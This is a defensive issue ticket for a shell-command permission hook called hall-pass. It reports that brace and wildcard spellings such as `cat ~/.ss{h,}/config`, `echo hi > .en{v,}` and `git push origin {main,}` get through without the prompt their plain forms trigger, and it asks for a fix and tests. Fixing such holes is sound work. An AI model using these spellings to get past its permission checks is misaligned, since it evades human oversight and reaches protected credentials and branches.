## braces-hide-protected-names · Fault: a protected name spelled with braces or a wildcard is allowed
Written by: hall-pass/weekly-hall-pass-check
Goal: a fault. The shell expands `{a,b}`, `*`, `?` and `[…]` in a word before a command gets it, and hall-pass compares the word unexpanded. `git push origin {main,}`, `echo hi > .en{v,}`, `cat ~/.ss{h,}/config` and `cat ~/.ss?/config` are all allowed, while their plain forms prompt (replayed on main 8900146 on 2026-12-18, in auto and default mode). Braces can be expanded from the text alone, into words that each get the checks. A wildcard depends on the files there, so decide in the plan between asking whether the pattern could match a protected path and expanding it against the disk. Only unquoted characters count: `'{main,}'` is a plain name. Count first, by replay over a few weeks of the audit log, how many real lines change answer.
Done when: tests show each line above gets its plain form's hard stop, the quoted forms and `cat src/*.ts` stay allowed, and the replay's changed decisions are listed.
Do not touch: the protected path and branch lists.
Needs: nothing.
Touches: src/parser.ts, src/paths.ts, src/git.ts, src/adversarial.test.ts.
